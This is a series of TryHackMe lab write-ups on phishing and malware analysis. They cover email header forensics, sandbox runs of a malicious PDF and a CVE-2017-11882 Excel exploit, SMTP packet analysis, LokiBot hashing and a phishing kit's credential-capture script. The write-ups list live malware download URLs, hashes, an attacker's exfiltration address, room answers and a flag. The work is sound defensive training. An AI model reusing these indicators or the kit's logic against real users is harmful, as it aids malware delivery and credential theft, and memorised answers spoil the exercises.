[![Tools](https://img.shields.io/badge/Tools-Thunderbird%20%7C%20CyberChef%20%7C%20APIVoid-orange?style=for-the-badge)](https://github.com)

**An end-to-end investigation and analysis write-up of malicious email artifacts, header inspection, payload extraction, and indicator defanging.**

---

</div>

## 📌 Table of Contents
- [Overview](#-overview)
- [Learning Objectives](#-learning-objectives)
- [Key Skills & Tools Covered](#-key-skills--tools-covered)
- [Step-by-Step Investigation Walkthrough](#-step-by-step-investigation-walkthrough)
  - [Task 1 & 2: Email Inspection & Domain Verification](#task-1--2-email-inspection--domain-verification)
  - [Task 3 & 4: Network Hops & Raw Header Analysis](#task-3--4-network-hops--raw-header-analysis)
  - [Task 5: Email Body & Encoded Attachment Analysis](#task-5-email-body--encoded-attachment-analysis)
  - [Task 6: Brand Impersonation & BEC Analysis](#task-6-brand-impersonation--bec-analysis)
  - [CyberChef Processing & IoC Defanging](#cyberchef-processing--ioc-defanging)
  - [Task 7: Room Completion](#task-7-room-completion)
- [Repository Structure & Image Placement](#-repository-structure--image-placement)

---

## 🎯 Overview
This repository documents the detailed walkthrough and investigation methodology for the **Phishing Emails 1** room on TryHackMe. As a SOC Level 1 Analyst, understanding how to dissect phishing emails is crucial for triage, extracting Indicators of Compromise (IoCs), and mitigating initial access vector threats.

![Room Tasks Overview]<img width="1365" height="645" alt="1 9" src="https://github.com/user-attachments/assets/7d86dc0d-ece1-432b-802b-3b9711e3e70f" />

---

## 🧠 Learning Objectives
* ✉️ **Email Architecture:** Understand envelopes, headers, message bodies, and attachments.
* 🔎 **Header Forensics:** Trace email server hops using `X-Originating-IP`, `Received`, and authentication controls (`SPF`, `DKIM`, `DMARC`).
* 🔓 **Payload Decoding:** Safely inspect and decode Base64 encoded email attachments without execution.
* 🛡️ **IoC Handling:** Process, normalize, and defang network artifacts before documentation.

---

## 🛠️ Key Skills & Tools Covered

| Tool / Concept | Category | Purpose / Utility |
| :--- | :--- | :--- |
| **Mozilla Thunderbird** | Email Client | Inspecting `.eml` files, visual layout triage, and viewing raw source headers |
| **Mousepad** | Text Editor | Direct examination of raw text-based email exports (`.txt`) |
| **CyberChef** | Data Analysis | Base64 decoding, string transformations, and IP/Domain defanging |
| **APIVoid** | Threat Intelligence | Decoding Base64 attachments and generating safe document previews |
| **Header Forensics** | SOC Triage | Identifying originating senders, spoofed domains, and infrastructure hops |

---

## 🚀 Step-by-Step Investigation Walkthrough

### Task 1 & 2: Email Inspection & Domain Verification
The investigation begins by inspecting `email1.eml` within Mozilla Thunderbird to evaluate sender details and visual layout.

![Thunderbird Email 1 View]<img width="673" height="647" alt="1 1" src="https://github.com/user-attachments/assets/47eae2f0-b1dc-48ca-8206-a24854b57142" />

* **From Header:** `newsletters@ant.anki-tech.com`
* **Recipient:** `alexa@yahoo.com`
* **Subject:** `Help protect your budget by protecting your home`
* **Observation:** Thunderbird automatically restricted remote content to prevent tracking pixels and malicious external calls.

---

### Task 3 & 4: Network Hops & Raw Header Analysis
By pressing `Ctrl + U` in Thunderbird, we open the raw message source for `email1.eml` to analyze network headers.

![Email 1 Source Code]<img width="677" height="645" alt="1 2" src="https://github.com/user-attachments/assets/cba1ea17-e7d5-40b6-ba90-9392af140733" />

* **Originating IP Address:** `43.255.56.161` (Extracted from `X-Originating-Ip`)
* **Return-Path:** `reback-a3970-837890-838253-c8b776d9=952622232=8@ant.anki-tech.com`
* **Email Security Checks:** 
  * `SPF`: `pass`
  * `DKIM`: `pass`
  * `DMARC`: `pass`

---

### Task 5: Email Body & Encoded Attachment Analysis
Next, we examine `email2.txt`, which contains a raw MIME attachment encoded in Base64.

![Email 2 Attachment Raw Text]<img width="671" height="644" alt="1 3" src="https://github.com/user-attachments/assets/f111614c-4340-4cbd-b14e-ef712d88318e" />

* **Attachment Filename:** `zmqpalgh.pdf`
* **Content-Type:** `application/pdf`
* **Encoding Type:** `base64`

To analyze the file safely, the raw Base64 string was extracted and passed into an online decoder tool (APIVoid) to render the attachment safely.

![APIVoid PDF Generation]<img width="1365" height="645" alt="1 4" src="https://github.com/user-attachments/assets/5b0dafad-53d2-4ee5-8153-7639b9a01c2b" />

---

### Task 6: Brand Impersonation & BEC Analysis
In `email3.eml`, we analyze an email purporting to be an official order confirmation from **Home Depot**.

![Thunderbird Email 3 View]<img width="674" height="646" alt="1 5" src="https://github.com/user-attachments/assets/b08a7bb6-16ff-4adb-8ebc-88b942f0322a" />

* **Sender Display Name:** `Thank you! Home Depot`
* **Actual Sending Address:** `support@teckbe.com`
* **Phishing Tactic:** Domain Mismatch / Brand Impersonation (`Home Depot` vs `teckbe.com`).

We then inspect the raw source code of `email3.eml` to pull back-end server indicators.

![Email 3 Source Code]<img width="672" height="645" alt="1 6" src="https://github.com/user-attachments/assets/e3d58e5b-b9c3-4069-8206-d3b3f1ba7a47" />

* **Originating IP:** `103.234.236.83`
* **Receiving Mail Server Domain:** `atlas102.free.mail.gq1.yahoo.com`

---

### CyberChef Processing & IoC Defanging
To ensure safety in incident reports, all malicious network indicators must be defanged prior to distribution.

#### 1️⃣ Defanging Originating IP Address
Using CyberChef's `Defang IP Addresses` operation:

![Defanging IP Address in CyberChef]<img width="1365" height="646" alt="1 7" src="https://github.com/user-attachments/assets/37f0999a-e5d1-4fad-a718-936c7d72d536" />

* **Raw IP:** `103.234.236.83`
* **Defanged IP:** `103[.]234[.]236[.]83`

#### 2️⃣ Verifying Mail Server Domain String
Using CyberChef to verify and standardize the receiving mail domain:

![Analyzing Domain in CyberChef]<img width="1364" height="641" alt="1 8" src="https://github.com/user-attachments/assets/a5def9ab-adf3-43e5-ba02-1da5ee96154d" />

* **Mail Server Domain:** `atlas102.free.mail.gq1.yahoo.com`

---

### Task 7: Room Completion
All questions and tasks for the room were successfully completed.

![Room Completed Banner]<img width="1365" height="647" alt="2" src="https://github.com/user-attachments/assets/a2879186-0fcc-462b-9e6b-ea11291c67ca" />

---




# TryHackMe: Phishing Emails 3 - Writeup & Analysis

## Overview
This repository contains a detailed walkthrough and analysis report for the **Phishing Emails 3** room on TryHackMe. The investigation covers email header inspection, sandbox dynamic analysis using ANY.RUN, metadata extraction, and exploit identification across multiple phishing scenarios involving malicious PDF documents and Excel spreadsheets.

* **Category:** Digital Forensics & Incident Response (DFIR) / Phishing Analysis
* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Tools Used:** 
  * Mozilla Thunderbird
  * ANY.RUN Interactive Malware Analysis Sandbox
  * ExifTool / PDF & Office Metadata Tools
  * Linux Terminal

---

## Task 8: Case 1 & Case 2 — Email & PDF Malware Analysis

### 1. Phishing Email Analysis (Netflix Phishing Email)
The investigation begins with analyzing an incoming email claiming that a Netflix account is on hold due to billing issues.

![Netflix Email Preview]<img width="676" height="646" alt="1 1" src="https://github.com/user-attachments/assets/7057c513-66f1-4af7-9e0a-2de1a07611ae" />

#### Header Analysis
Inspecting the email headers using Mozilla Thunderbird reveals inconsistencies between the claimed sender, the envelope domain, and authentication protocols:

![Netflix Email Source Headers]<img width="678" height="618" alt="1 2" src="https://github.com/user-attachments/assets/58b27f2d-9605-4222-8341-7d23efc4538a" />

![Thunderbird Link Context Menu]<img width="675" height="645" alt="1 3" src="https://github.com/user-attachments/assets/fd3ef607-58e3-40b3-a0af-92835022fb59" />

* **From Header:** `N e t f l i x <JGQ47wazXe1xyVBrkeDg-JOg7ODDQwWdR@JOg7ODDQwWdR-yVkCaBKTNp.gogolecloud.com>`
* **Return-Path:** `<postmaster@etekno.xyz>`
* **X-Originating-IP:** `209.85.167.226`
* **SPF Record:** `none` (Domain `etekno.xyz` does not designate permitted sender hosts)
* **DMARC Record:** `unknown`

---

### 2. Malicious Document Analysis (`Payment-updateid.pdf`)
The second scenario involves analyzing a PDF file (`Payment-updateid.pdf`) submitted to ANY.RUN for dynamic sandbox execution.

![PDF Open & Initial Sandbox View]<img width="1365" height="645" alt="2 1" src="https://github.com/user-attachments/assets/de72d911-6b2b-43c6-8e05-530af783551d" />

#### Sandbox Execution & Indicator Details
The sample runs inside a Windows 7 32-bit virtual machine environment:

![ANY.RUN Process Details and Score]<img width="1365" height="646" alt="2 2" src="https://github.com/user-attachments/assets/3c9c2f89-9d72-4186-8f30-4385218dc30b" />

![PDF File Hashes and EXIF Metadata]<img width="1365" height="646" alt="2 3" src="https://github.com/user-attachments/assets/8bc561ad-c761-4504-9a56-8e66f141dcb0" />

![ANY.RUN Network Connections]<img width="1365" height="647" alt="2 4" src="https://github.com/user-attachments/assets/97c980d3-8ad4-4866-937e-8ca20503a623" />

![ANY.RUN Threat Activity & Indicators]<img width="1365" height="646" alt="2 5" src="https://github.com/user-attachments/assets/f4b5ed8a-a2ee-4bff-87df-5a944eeda1b7" />

#### File Metadata & Hashes
| Attribute | Value |
| :--- | :--- |
| **Filename** | `Payment-updateid.pdf` |
| **File Size** | `188.67 KB` |
| **MIME Type** | `application/pdf` |
| **PDF Version** | `1.7` |
| **Author** | `PayPal Support` |
| **Creator / Producer** | `Microsoft® Word 2016` |
| **Creation Date** | `2021:03:10 19:22:08+08:00` |
| **MD5 Hash** | `4A2775EAE2EBEF41901A3F08D3B857C8` |
| **SHA1 Hash** | `8B3439F5EA2F20C6BE329C4C6B8EAA9CC439233B` |
| **SHA256 Hash** | `CC6F1A04B10BCB168AEEC8D870B97BD7C20FC161E8310B5BCE1AF8ED420E2C24` |

#### Extracted Network IOCs
* **Malicious Connection:** `2.16.107.24:443` (`acroipm2.adobe.com`)
* **Malicious Traffic:** `142.250.186.132` (`www.google.com`)
* **Network Threat:** `svchost.exe` (PID: 1776) triggered `ET INFO TLS Handshake Failure`

---

## Task 9: Case 3 — Excel Exploit Analysis (CVE-2017-11882)

The third scenario covers an Excel spreadsheet attachment (`CBJ200620039539.xlsx`) that weaponizes an old Microsoft Office vulnerability to trigger remote code execution.

![Excel Execution and EQNEDT32 Process]<img width="1365" height="645" alt="3 1" src="https://github.com/user-attachments/assets/89c181a0-6e8c-40ce-9c6a-1d96bb0ee80e" />

### Hashes & File Information

![Excel Hashes and File Structure]<img width="1365" height="645" alt="3 2" src="https://github.com/user-attachments/assets/c590eb27-9137-4cb1-b82e-e96cf8f7d7eb" />

* **Filename:** `CBJ200620039539.xlsx`
* **File Size:** `15.05 KB`
* **MIME Type:** `application/vnd.openxmlformats-officedocument.spreadsheetml.sheet`
* **MD5 Hash:** `F7F4EC2A0ADC9CC33CDBC7D548A6BEF9`
* **SHA1 Hash:** `D460315F92AA3DCA63617431883834ED94C09F45`
* **SHA256 Hash:** `5F94A66E0CE78D17AFC2DD27FC17B44B3FFC13AC5F42D3AD6A5DCFB36715F3EB`

---

### Dynamic Execution & Network Connections

![DNS Requests and Network Traffic]<img width="1365" height="647" alt="3 3" src="https://github.com/user-attachments/assets/a29fc983-7cbf-42bf-9460-6f65072a4b3e" />

![Behavioral Activities and CVE Exploitation]<img width="1365" height="644" alt="3 4" src="https://github.com/user-attachments/assets/fe8acfa9-5ebe-4b14-80a0-6d111749ba88" />

#### Process Execution Flow
1. `EXCEL.EXE /dde` (PID: `1016`) — Initial document execution.
2. `EQNEDT32.EXE -Embedding` (PID: `1068`) — Equation Editor vulnerability triggered (**CVE-2017-11882**).
3. `ntvdm.exe -i1` (PID: `1328`) — Spawns as part of payload execution.

#### HTTP Requests & Malicious URLs
| Host Domain | IP Address | Status Code | URL Target |
| :--- | :--- | :--- | :--- |
| `biz9holdings.com` | `204.11.56.48` | `302 Found` | `http://biz9holdings.com/INVOICE/COVID19.exe` |
| `findresults.site` | `103.224.182.251` | `302 Found` | `http://findresults.site/?rpid=2POQ7BC1G` |
| `ww38.findresults.site` | `75.2.11.242` | `200 OK` | `http://ww38.findresults.site/?rpid=2POQ7BC1G&subid1=...` |

---

## Task Questions & Answers Summary

| Task # | Question / Analysis Point | Finding / Value |
| :--- | :--- | :--- |
| **Task 8** | PDF Sandbox Threat Score | `50 / 100` |
| **Task 8** | PDF Author Metadata | `PayPal Support` |
| **Task 8** | Primary Process Executed | `AcroRd32.exe` (PID: `2088`) |
| **Task 9** | Exploited Vulnerability CVE | `CVE-2017-11882` |
| **Task 9** | Exploit Process Name | `EQNEDT32.EXE` |
| **Task 9** | First Download URL Target | `http://biz9holdings.com/INVOICE/COVID19.exe` |

---

## Room Completion

![TryHackMe Room Completed]<img width="1365" height="644" alt="4" src="https://github.com/user-attachments/assets/b10f890f-69a6-4b6c-834f-94688532d561" />

* **Completed Tasks:** 10 / 10
* **Status:** Completed




# TryHackMe: Phishing Emails 4 & Wireshark PCAP Traffic Analysis

## Overview
This writeup documents the network traffic analysis of email communications and packet captures (`traffic.pcap`) captured using Wireshark. The investigation focuses on SMTP traffic inspection, protocol responses, error codes, email delivery failure tracking, user-agent/X-Mailer identification, and attachment extraction.

* **Category:** Digital Forensics & Incident Response (DFIR) / Network Traffic Analysis
* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Tools Used:** 
  * Wireshark (Network Protocol Analyzer)
  * Linux Terminal

---

## Technical Analysis & Walkthrough

### 1. SMTP Handshake & TCP Session Inspection
Analyzing initial connection packets between internal host `10.12.19.101` and remote IP `67.97.216.244` over TCP port `1042`.

![TCP Handshake and Connection Analysis]<img width="672" height="647" alt="1 1" src="https://github.com/user-attachments/assets/c9008683-349f-4a06-96fb-dd78c2293bb6" />

---

### 2. Identifying Spam Filters & Blocklists (`smtp.response.code`)
Filtering for SMTP response codes to identify rejected connections. Frame 73 shows connection attempts from `17.171.2.68` to internal host `10.12.19.101` triggering IP lookup checks (`dnsbl-lookup.cgi?ip=173.66.46.112`).

![SMTP Filter and Spamhaus Blocked IP Check]<img width="677" height="645" alt="1 2" src="https://github.com/user-attachments/assets/9a2d0860-5dfb-40f6-9190-b80dd2d3ea09" />

---

### 3. Service Banners & Mail Server Greetings (`smtp.response.code==220`)
Filtering for code `220` (SMTP Service Ready Banners) highlights incoming connections from external IPs, including `216.97.88.9` sending an ESMTP Sendmail greeting (`unicode.org`).

![SMTP 220 Service Ready Banners]<img width="678" height="644" alt="1 3" src="https://github.com/user-attachments/assets/71ac1222-cfdc-4472-92bb-c2f3ef5357e2" />

---

### 4. Spamhaus Real-time Blackhole List (RBL) Rejection Analysis
Filtering string searches for `spamhaus` reveals SMTP code `553 5.3.0 Email blocked using spamhaus.org`, pointing to malicious origin IP `173.66.46.112`.

![Spamhaus String Match Analysis]<img width="682" height="644" alt="1 4" src="https://github.com/user-attachments/assets/179ba617-7752-4fb8-a4ba-e6c4fffc476b" />

---

### 5. Mailbox Rejection Verification (`553 Requested action not taken`)
Inspecting packet #156 reveals the explicit SMTP error parameters: `553 5.3.0 Email blocked using spamhaus.org - see http://www.spamhaus.org`.

![SMTP Response 553 Detailed Inspection]<img width="675" height="642" alt="1 5" src="https://github.com/user-attachments/assets/e3d57cc9-1de3-4218-94ac-32e8ea948897" />

---

### 6. Storage & Security Block Rejections (`smtp.response.code==552`)
Searching for error code `552` (Requested mail action aborted) reveals incoming connections from `173.194.66.27` returning `552-5.7.0 This message was blocked because its content presents a potential security issue`.

![SMTP Response 552 Security Block Analysis]<img width="678" height="645" alt="1 6" src="https://github.com/user-attachments/assets/62e4f125-722a-45f1-88cc-5934d3d79ac7" />

---

### 7. Full Session Stream & Rejection Trace
Tracking the full ESMTP conversation showing `EHLO unicode.org` followed by `MAIL FROM:<MAILER-DAEMON@unicode.org>` resulting in security rejections.

![SMTP Conversation Stream Tracking]<img width="679" height="643" alt="2 1" src="https://github.com/user-attachments/assets/d2658f18-7088-4f0f-8f0e-a051f1b82672" />

---

### 8. Attachment Extraction & MIME Encapsulation Analysis
Filtering for packet payloads containing raw email body MIME data shows `Content-Disposition: attachment; filename="document.zip"`.

![Extracting Attachment Name document.zip]<img width="679" height="647" alt="2 2" src="https://github.com/user-attachments/assets/6e8fb34d-b687-444f-b3d8-8decc40462d8" />

---

### 9. Delivery Failure Message Tracking (Non-Delivery Reports - NDR)
Analyzing delivery failure notifications inside packet #270 reveals failure reason `Host 212.253.25.152 is not responding` when attempting delivery to recipient `talkback@mozilla.org`.

![Delivery Failure Notification Trace]<img width="680" height="647" alt="2 3" src="https://github.com/user-attachments/assets/1a225b5b-3ac2-40ed-8f65-85970269032f" />

---

### 10. Email Client Profiling via `X-Mailer` Headers (`imf`)
Filtering for Internet Message Format (`imf`) headers reveals mail client metadata:
`X-Mailer: Microsoft Outlook Express 6.00.2600.0000` and `X-MimeOLE: Produced By Microsoft MimeOLE V6.00.2600.0000`.

![Extracting X-Mailer User-Agent Metadata]<img width="678" height="644" alt="2 4" src="https://github.com/user-attachments/assets/69b0bbdb-a820-4733-bc86-52f02be02d48" />

---

### 11. Malicious Executable Attachment Identification (`attachment.scr`)
Inspecting encapsulated multipart attachments reveals an executable payload named `attachment.scr` (`Content-Type: application/octet-stream`), containing Base64 encoded PE headers starting with `TVqQAAMAAAA...`.

![Identifying Suspicious Executable Payload attachment.scr]<img width="676" height="646" alt="2 5" src="https://github.com/user-attachments/assets/ecc1a70f-f3cc-4490-a105-1623f283c213" />

---

## Room Completion

![Phishing Prevention Banner]<img width="651" height="326" alt="3" src="https://github.com/user-attachments/assets/c6e63091-cf32-4388-a6db-48fbd178a982" />

---

## Summary of Key Findings & Network IOCs

| Parameter / Indicator | Extracted Value / Finding |
| :--- | :--- |
| **Internal Receiver Host** | `10.12.19.101` |
| **Blocked Origin IPs** | `173.66.46.112`, `173.194.66.27`, `216.97.88.9` |
| **RBL Blocklist Used** | `spamhaus.org` |
| **SMTP Error Codes** | `553` (Blocked by RBL) / `552` (Content/Security issue) |
| **Extracted Mail Client** | `Microsoft Outlook Express 6.00.2600.0000` |
| **Extracted Attachments** | `document.zip`, `attachment.scr` (PE Executable File) |
| **Failed Recipient Address** | `talkback@mozilla.org` |




# TryHackMe: Greenholt v2 Phishing Email Forensics & Header Analysis

## Executive Summary
This investigation analyzed a suspicious phishing email artifact (`challenge.eml`) disguised as an official SWIFT payment confirmation. Forensic analysis revealed a spoofed sender domain, failed email authentication controls, and a malicious Cabinet archive attachment (`SWT_#09674321____PDF__.CAB`). Hash identification verified the attachment as **Trojan.MSIL/Loki (LokiBot)**, a prominent info-stealer. 

**Core SOC Takeaway:** Security controls should strictly enforce DMARC `quarantine`/`reject` policies and block executable/archive attachments with deceptive double extensions (`.PDF__.CAB`) at the secure email gateway (SEG) boundary.

---

## Overview
This documentation details the forensic investigation of a suspicious email artifact (`challenge.eml`) as part of the Greenholt v2 challenge on TryHackMe. The analysis encompasses email header examination, IP intelligence gathering via WHOIS, SPF/DMARC domain authentication checks, payload hash extraction, and VirusTotal threat analysis.

* **Category:** Digital Forensics & Incident Response (DFIR) / Email Analysis
* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Tools Used:** 
  * Mozilla Thunderbird (Email Client / Raw Source Viewer)
  * Linux Terminal (`sha256sum`)
  * Whois / ARIN Lookup
  * MXToolbox (SPF & DMARC Record Lookup)
  * VirusTotal

---

## Table of Contents
* [Executive Summary](#executive-summary)
* [Overview](#overview)
* [Technical Analysis & Walkthrough](#technical-analysis--walkthrough)
  * [1. Initial Email Content Inspection](#1-initial-email-content-inspection)
  * [2. Identifying Subject & Lure Details](#2-identifying-subject--lure-details)
  * [3. Raw Email Header Analysis & Authentication Failures](#3-raw-email-header-analysis--authentication-failures)
  * [4. Originating IP Identification](#4-originating-ip-identification)
  * [5. IP WHOIS Reconnaissance](#5-ip-whois-reconnaissance)
  * [6. Domain Authentication Analysis: SPF Lookup](#6-domain-authentication-analysis-spf-lookup)
  * [7. Domain Authentication Analysis: DMARC Lookup](#7-domain-authentication-analysis-dmarc-lookup)
  * [8. MIME Body & Malicious Payload Attachment Analysis](#8-mime-body--malicious-payload-attachment-analysis)
  * [9. File Hash Extraction (SHA-256)](#9-file-hash-extraction-sha-256)
  * [10. VirusTotal Malicious Payload Analysis](#10-virustotal-malicious-payload-analysis)
* [Room Completion](#room-completion)
* [Summary of Key Findings & Indicators of Compromise (IOCs)](#summary-of-key-findings--indicators-of-compromise-iocs)

---

## Technical Analysis & Walkthrough

### 1. Initial Email Content Inspection
Opening `challenge.eml` in Mozilla Thunderbird reveals a lure message pretending to be a SWIFT funds transfer confirmation from `Mr. James Jackson <info@mutawamarine.com>` sent to `webmaster@redacted.org`. An attachment named `SWT_#09674321____PDF__.CAB` (400 KB) is embedded.

![Initial Phishing Email Inspection in Thunderbird]<img width="679" height="643" alt="1 1" src="https://github.com/user-attachments/assets/627a3ae6-2634-4e20-805d-50dfebfb4be8" />

---

### 2. Identifying Subject & Lure Details
Extracting the subject line (`Transfer Reference Number:(09674321)`) used in the financial pretexting attack.

![Subject Line Analysis]<img width="676" height="643" alt="1 2" src="https://github.com/user-attachments/assets/8b51591d-c37b-4b4d-a0b5-4a467cb0e818" />

---

### 3. Raw Email Header Analysis & Authentication Failures
Inspecting the raw email source in Thunderbird reveals critical metadata headers:
* **Return-Path:** `<info@mutawamarine.com>`
* **Received-SPF:** `fail` (Domain `mutawamarine.com` does not designate sending IP as permitted)
* **DMARC:** `unknown`

![Raw Email Header Inspection]<img width="679" height="645" alt="1 3" src="https://github.com/user-attachments/assets/98aa51c7-541b-4c10-8428-e7a64dba2dd7" />

---

### 4. Originating IP Identification
Tracing the hop headers (`Received: from ...`) isolates the true sending IP address `192.119.71.157` (`hwsrv-737338.hostwindsdns.com`).

![Originating IP Extraction]<img width="677" height="647" alt="1 4" src="https://github.com/user-attachments/assets/4254b482-2eb8-4e70-ab28-1c6ebfb6de22" />

---

### 5. IP WHOIS Reconnaissance
Performing a WHOIS lookup on IP `192.119.71.157` identifies the hosting provider as **HostPapa** (NetRange: `192.119.64.0 - 192.119.127.255`, OrgName: `HostPapa`, OrgId: `HOSTP-7`).

![WHOIS IP Analysis]<img width="1365" height="644" alt="1 5" src="https://github.com/user-attachments/assets/ff3e978d-7901-4061-ae64-33d25602d7f3" />

---

### 6. Domain Authentication Analysis: SPF Lookup
Querying MXToolbox for `mutawamarine.com`'s SPF record yields:
`v=spf1 include:spf.protection.outlook.com -all`
Since the email originated from HostPapa (`192.119.71.157`) and not Microsoft Outlook servers, the SPF check correctly failed.

![MXToolbox SPF Record Lookup]<img width="1365" height="647" alt="1 6" src="https://github.com/user-attachments/assets/2bf946a0-7b0b-40f7-9ad0-b4c343512973" />

---

### 7. Domain Authentication Analysis: DMARC Lookup
Querying MXToolbox for DMARC records reveals:
`v=DMARC1; p=quarantine; fo=1`
The domain has configured DMARC policy to quarantine messages failing authentication checks.

![MXToolbox DMARC Record Lookup]<img width="1365" height="647" alt="1 7" src="https://github.com/user-attachments/assets/bb04d972-5f69-4c8e-af24-56f8810127ab" />

---

### 8. MIME Body & Malicious Payload Attachment Analysis
Inspecting the MIME structure shows HTML body styling followed by the attachment definition:
* **Content-Type:** `application/octet-stream`
* **Filename:** `SWT_#09674321____PDF__.CAB` (Double extension masquerading as a PDF)

![MIME Attachment Source Analysis]<img width="676" height="645" alt="1 8" src="https://github.com/user-attachments/assets/8a1cba2c-cf68-4037-a693-cba8b97a669c" />

---

### 9. File Hash Extraction (`SHA-256`)
In the Linux Terminal, calculating the SHA-256 hash of the extracted `.CAB` file:

sha256sum SWT_#09674321____PDF__.CAB
# Hash: 2e91c533615a9bb8929ac4bb76707b2444597ce063d84a4b33525e25074fff3f

![SHA-256 Hash Generation]<img width="679" height="646" alt="1 9" src="https://github.com/user-attachments/assets/fa8224d6-fe11-4ccf-ae94-1cde6e929bce" />

---

### 10. VirusTotal Malicious Payload Analysis
Submitting the SHA-256 hash to VirusTotal yields **51/64 security vendor detections**. The file is identified as a malicious loader/stealer associated with the **Trojan.MSIL/Loki** (LokiBot) malware family.

![VirusTotal Threat Detection Results]<img width="1365" height="647" alt="1 10" src="https://github.com/user-attachments/assets/184a7eb2-0cdc-470b-80a7-358bf45042c5" />

---

## Room Completion

![TryHackMe Greenholt v2 Room Completion]<img width="1365" height="646" alt="1 11" src="https://github.com/user-attachments/assets/f6ac4b7c-3452-42fe-bcf3-c0e6b4b6dd9e" />

---

## Summary of Key Findings & Indicators of Compromise (IOCs)

| Parameter / Indicator | Extracted Value / Finding |
| :--- | :--- |
| **Sender Address** | `Mr. James Jackson <info@mutawamarine.com>` |
| **Recipient Address** | `webmaster@redacted.org` |
| **Reply-To Address** | `info.mutawamarine@mail.com` |
| **Originating IP** | `192.119.71.157` |
| **IP Hosting Provider** | HostPapa / Hostwinds |
| **SPF Result** | `FAIL` (Unauthorized sending IP) |
| **DMARC Policy** | `p=quarantine` |
| **Attachment Filename** | `SWT_#09674321____PDF__.CAB` |
| **Attachment SHA-256** | `2e91c533615a9bb8929ac4bb76707b2444597ce063d84a4b33525e25074fff3f` |
| **Malware Family** | Trojan.MSIL/Loki (LokiBot / Kryptik) |





# Snapped Phish-ing Line – TryHackMe Writeup

## Overview
This writeup documents the step-by-step investigation of the **Snapped Phish-ing Line** challenge room on TryHackMe. The objective is to analyze a captured phishing kit, trace its internal mechanisms, inspect server configurations, identify exfiltrated data pathways, and recover the hidden flag.

---

## Lab Execution & Findings

### Step 1: Initial Lab Environment Setup
The target Virtual Machine was booted up to access the dedicated forensic analysis desktop environment. This provided access to the terminal, web browser, and local file system required for the investigation.
![Initial Setup]<img width="674" height="644" alt="1 1" src="https://github.com/user-attachments/assets/05fb0f05-61de-4d82-80d0-dfd8d2c0fa89" />

### Step 2: Investigating the Web Server Root Directory
Navigated to `/var/www/html/` to list all web documents and discover directory structures. This revealed the underlying files and folders making up the hosted phishing site.
![Directory Listing]<img width="678" height="646" alt="1 2" src="https://github.com/user-attachments/assets/736c5079-5b38-48ce-9b08-ec237072d445" />

### Step 3: Analyzing `index.php` Source Code
Inspected `index.php` using a text editor to analyze how incoming HTTP requests are handled. The code revealed initial parameter checks and redirection rules used to route victims to the phishing page.
![index.php Analysis]<img width="676" height="645" alt="1 3" src="https://github.com/user-attachments/assets/5388bbc0-79b9-4ecf-927d-628f95aa8fef" />

### Step 4: Extracting Network Connections (`netstat`)
Executed `netstat -tuln` in the terminal to inspect all active listening ports and network connections. This verified which web and service ports were actively running on the host.
![Netstat Execution]<img width="668" height="647" alt="1 4" src="https://github.com/user-attachments/assets/4ede007e-3cbd-4576-b429-941b2f6677b5" />

### Step 5: Checking Running Processes (`ps aux`)
Ran `ps aux` to trace running system processes and identify active web services. This confirmed Apache and PHP background processes were executing from the web directory.
![Process Listing]<img width="673" height="641" alt="1 5" src="https://github.com/user-attachments/assets/d7bdae94-4581-42f4-8c30-d75c7aab80e8" />

### Step 6: Reviewing Web Server Virtual Host Configuration
Inspected `/etc/apache2/sites-enabled/` to examine active Apache site configurations. This uncovered active domain aliases, document roots, and path rewrite rules configured on the server.
![Apache Config]<img width="1365" height="646" alt="1 6" src="https://github.com/user-attachments/assets/1358d5cb-ea5b-41dc-b0c4-62775880431c" />

### Step 7: Inspecting Phishing Directory Structure
Navigated directly to the extracted phishing kit directory to identify processing scripts and asset folders. This mapped out the core files responsible for handling victim interactions.
![Phishing Kit Directory]<img width="1365" height="646" alt="1 7" src="https://github.com/user-attachments/assets/52c88667-247b-40fd-b2b1-2ab01f0aca30" />

### Step 8: Examining Credential Capture Logic
Reviewed the core processing script to determine how user input is captured and formatted. The script constructs log entries containing captured emails, passwords, victim IP addresses, and User-Agent strings.
![Credential Processing Logic]<img width="670" height="645" alt="1 8" src="https://github.com/user-attachments/assets/7c5c80c5-8bfd-476f-8d21-808ec8d6e117" />

### Step 9: Locating Stored Victim Credentials
Searched the phishing kit files to locate where captured credentials and telemetry are saved locally. Discovered log files used by the attacker to temporarily store intercepted credentials.
![Exfiltrated Logs]<img width="671" height="645" alt="1 9" src="https://github.com/user-attachments/assets/3a8381e6-e758-4658-a65e-e5ee15afa5c7" />

### Step 10: Tracing Exfiltration Mail Routing Configuration
Inspected `submit.php` to identify how captured data is transmitted externally. The script compiles victim credentials into an email payload for exfiltration via PHP mail functions.
![Exfiltration Configuration]<img width="679" height="647" alt="1 10" src="https://github.com/user-attachments/assets/169ab471-253c-4a83-9a2d-5c7e86494f24" />

### Step 11: Identifying Attacker Email & C2 Infrastructure
Analyzed line 49 of `submit.php` to extract hardcoded attacker details. The variable `$send` revealed the attacker's primary exfiltration address as `m3npat@yandex.com`.
![Attacker C2 Details]<img width="680" height="644" alt="1 11" src="https://github.com/user-attachments/assets/3460a372-b38c-4858-8a52-9000d917f2f0" />

### Step 12: Triggering the Flag / Secret Output
Navigated to the target endpoint using the Firefox browser to execute the final stage of the kit script. This successfully rendered the hidden secret key directly in the browser output.
* **Secret Key:** `fUxSVV8zSHRfaFQxd195NExwe01VAo=`
![Secret Flag Extraction]<img width="680" height="646" alt="1 12" src="https://github.com/user-attachments/assets/2ab66d76-d09e-4764-b1e0-1c27463f210e" />

### Step 13: Lab Completion
Submitted the extracted flag into the TryHackMe platform. The flag was verified successfully, completing the **Snapped Phish-ing Line** challenge.
![Lab Completion]<img width="1365" height="646" alt="1 13" src="https://github.com/user-attachments/assets/33c8ccf7-25ba-43b3-8e0c-5f55704de4d4" />

---

## Key Findings & Security Summary

| Parameter | Extracted Detail |
| :--- | :--- |
| **Phishing Target** | Microsoft Office365 / Outlook Update |
| **Attacker Exfiltration Email** | `m3npat@yandex.com` |
| **Primary Artifact Script** | `submit.php` |
| **Captured Secret / Flag** | `fUxSVV8zSHRfaFQxd195NExwe01VAo=` |




# TryHackMe: Traffic Analysis Basics Write-up

This repository contains the walkthrough, answers, and network traffic analysis process for the **Traffic Analysis Basics** room on TryHackMe.

---

## 🚀 Room Overview

* **Room Name:** Traffic Analysis Basics
* **Category:** Network Security / Traffic Analysis
* **Platform:** [TryHackMe](https://tryhackme.com/)

---

## 🛠️ Walkthrough & Analysis

### Scenario 1: Basic Web & File Traffic Analysis

